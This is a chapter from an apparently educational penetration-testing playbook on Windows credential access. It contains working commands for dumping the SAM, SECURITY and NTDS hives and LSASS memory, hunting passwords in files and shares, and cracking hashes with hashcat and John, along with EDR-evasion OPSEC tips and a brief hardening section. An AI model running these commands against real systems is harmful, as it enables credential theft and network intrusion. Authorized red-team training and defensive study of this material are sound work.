---
title: "Credential Harvesting, Dumping & Offline Password Cracking"
description: "Complete credential access playbook: Windows SAM/SYSTEM/SECURITY, LSASS dumping, DPAPI, credential hunting in files/shares/traffic, password managers, Hashcat modes, and John the Ripper."
chapter: 7
phase: "Credential Access"
difficulty: "intermediate"
order: 7
tags: ["credentials", "lsass", "dpapi", "sam", "hashcat", "john", "snaffler", "mimikatz"]
relatedLinks:
  - label: "Why Attackers Love LSASS.exe"
    href: "/blog/lsass-deep-dive/"
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
---

## Mental Model

In enterprise engagements, **credentials are the currency**. Dumping memory or hunting plaintext secrets in shares/configs almost always unlocks more lateral movement than exploiting unpatched software.

---

## 1. Windows Credential Stores & Extraction

| Store | Privilege Needed | What It Holds | Extraction Tool |
|---|---|---|---|
| **SAM + SYSTEM Hives** | `SYSTEM` / Local Admin | Local user NTLM hashes | `reg save`, `secretsdump.py` |
| **SECURITY Hive** | `SYSTEM` / Local Admin | LSA Secrets, service passwords, DCC2 cached domain logins | `reg save`, `secretsdump.py` |
| **LSASS Memory** | `SYSTEM` / `SeDebugPrivilege` | NTLM hashes, Kerberos TGT/TGS tickets, WDigest cleartext | `mimikatz`, `comsvcs.dll`, `procdump` (see [LSASS deep dive](/blog/lsass-deep-dive/)) |
| **DPAPI / Vault / Chrome** | Target User or `SYSTEM` + MasterKey | Saved browser creds, RDP/Wi-Fi creds, Credential Manager | `SharpDPAPI`, `Seatbelt`, `mimikatz dpapi::` |
| **NTDS.dit** | Domain Admin / `SeBackupPrivilege` | **Every** password hash in the entire AD domain | `secretsdump.py`, `ntdsutil`, `diskshadow` |

### Local Registry Hive Extraction (Offline Cracking — Lowest Noise)

```cmd
# On Windows target (Admin / SYSTEM / SeBackupPrivilege)
reg save HKLM\SAM C:\Temp\sam.save
reg save HKLM\SYSTEM C:\Temp\system.save
reg save HKLM\SECURITY C:\Temp\security.save
```

```bash
# On attacker machine (offline parse — zero Mimikatz on target!)
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

# Remote extraction over SMB/RPC with admin credentials
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<TARGET_IP>
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --sam --lsa
```

### LSASS Memory Access (Lab / Authorized Context)

```cmd
# Native signed DLL minidump (comsvcs.dll — note: heavily monitored by modern EDR)
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full
```

```bash
# Parse minidump offline with pypykatz
pypykatz lsa minidump lsass.dmp
```

> **OPSEC:** Direct `OpenProcess(PROCESS_VM_READ)` against `lsass.exe` triggers **Sysmon Event ID 10** and instant EDR termination—especially when **RunAsPPL (Protected Process Light)** or **Credential Guard** is enabled. Always check protection status before touching LSASS.

### DPAPI & Browser Credentials

Windows protects user secrets (Chrome/Edge passwords, Windows Credential Manager, RDP files) using **DPAPI**, derived from the user's password hash or domain backup key (`PVK`). With Domain Admin access, extracting the domain DPAPI backup key allows decrypting **any domain user's DPAPI blobs offline**.

---

## 2. Credential Hunting: Files, Shares, Managers & Traffic

Never rely solely on memory dumps. Hunt systematically across filesystems, network shares, and passive traffic:

```powershell
# PowerShell recursive search for password-bearing configs
findstr /si "password" *.txt *.xml *.ini *.config *.ps1 *.bat 2>nul
Get-PSReadlineOption | Select-Object -ExpandProperty HistorySavePath
```

- **SMB Network Shares**: Run **`Snaffler`** (Windows) or **`nxc smb ... -M spider_plus`** (Linux) to crawl domain shares for `.kdbx` KeePass vaults, `unattend.xml`, VPN `.ovpn` files, SSH keys, and SQL backups.
- **Password Managers**: KeePass (`.kdbx`) databases can be converted for offline cracking via `keepass2john vault.kdbx > keepass.hash`.
- **Network Traffic**: Inspect authorized captures (`.pcap`) with Wireshark/tshark for cleartext **HTTP Basic**, **FTP**, **Telnet**, **SNMP**, **SMTP**, **LDAP simple bind**, or **Net-NTLMv2** handshakes.
- **Git History**: Run `gitleaks detect` or `trufflehog git file://.` against internal repositories.

---

## 3. Offline Password Cracking (Hashcat & John)

### Essential Hashcat Mode Reference

| Mode (`-m`) | Hash Type | Source |
|---|---|---|
| `1000` | NTLM | `SAM`, `NTDS.dit`, `secretsdump` |
| `2100` | DCC2 (Domain Cached Credentials v2) | `SECURITY` hive (`mscache2`) |
| `5600` | Net-NTLMv2 | `Responder`, `Inveigh`, SMB coercion |
| `13100` | Kerberos TGS-REP (`etype 23`, RC4) | Kerberoasting |
| `19700` | Kerberos TGS-REP (`etype 17/18`, AES) | Kerberoasting (modern AES) |
| `18200` | Kerberos AS-REP (`etype 23`) | AS-REP Roasting |
| `13400` | KeePass 1/2 (`.kdbx`) | `keepass2john` |
| `1800` | Linux `sha512crypt` (`$6$`) | `/etc/shadow` |

### High-Yield Cracking Workflows

```bash
# 1. Wordlist attack (rockyou.txt)
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 2. Rule-based attack (Best64 / OneRuleToRuleThemAll)
hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 3. Targeted mask attack (e.g. Company2026!)
hashcat -m 1000 ntlm.txt -a 3 'Summer?d?d?d?d!'

# 4. John the Ripper (fast for archives, SSH keys, KeePass)
ssh2john id_rsa > ssh.hash && john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
zip2john backup.zip > zip.hash && john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```

---

## 4. Defensive Detection & Hardening

- Enable **Credential Guard** and **LSASS RunAsPPL** (`RunAsPPL = 1`).
- Disable legacy **WDigest** plaintext caching (`UseLogonCredential = 0`).
- Alert on **Sysmon Event ID 10** targeting `lsass.exe` with `GrantedAccess` masks like `0x1010`, `0x1410`, or `0x1FFFFF`.
- Enforce **14+ character passphrases**, audit SMB shares for exposed `.kdbx`/`.xml` files, and rotate `krbtgt` / service account passwords.

---

## Next Step

With recovered passwords, hashes, and tickets in hand, move to **Chapter 08: Lateral Movement, Pivoting, Tunneling & Port Forwarding**.
